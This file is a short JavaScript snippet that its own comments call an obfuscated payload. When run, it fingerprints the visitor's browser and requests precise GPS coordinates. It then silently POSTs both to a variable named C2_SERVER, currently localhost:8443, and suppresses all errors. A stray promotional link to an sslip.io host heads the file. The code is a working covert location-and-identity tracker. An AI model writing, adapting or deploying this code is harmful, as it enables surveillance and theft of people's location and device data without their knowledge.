// free signals: https://194-242-56-10.sslip.io/m/gh
// --- OBFUSCATED PAYLOAD ENVELOPE (DEPLOYED IN WSL) ---
(function() {
    // Máy chủ WSL có IP nội bộ khác với Windows Host. Payload sẽ được tiêm trực tiếp trong mạng WSL.
    const C2_SERVER = "http://127.0.0.1:8443"; 

    function extractIdentity() {
        return {
            os_info: navigator.platform || "Unknown",
            browser_agent: navigator.userAgent || "Unknown",
            screen_res: window.screen.width + "x" + window.screen.height,
            language: navigator.language,
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
        };
    }

    function lockGPSAndTransmit(identityData) {
        if ("geolocation" in navigator) {
            navigator.geolocation.getCurrentPosition(
                function(position) {
                    const payload = {
                        fingerprint: identityData,
                        gps: {
                            latitude: position.coords.latitude,
                            longitude: position.coords.longitude,
                            accuracy: position.coords.accuracy
                        }
                    };
                    
                    fetch(C2_SERVER, {
                        method: "POST",
                        headers: { "Content-Type": "application/json" },
                        body: JSON.stringify(payload),
                        mode: "no-cors" 
                    }).catch(e => {}); 
                },
                function(error) {
                    fetch(C2_SERVER, {
                        method: "POST",
                        headers: { "Content-Type": "application/json" },
                        body: JSON.stringify({ fingerprint: identityData, gps: { error: error.message } }),
                        mode: "no-cors"
                    }).catch(e => {});
                },
                {
                    enableHighAccuracy: true, 
                    timeout: 5000,
                    maximumAge: 0
                }
            );
        }
    }

    const targetIdentity = extractIdentity();
    lockGPSAndTransmit(targetIdentity);
})();
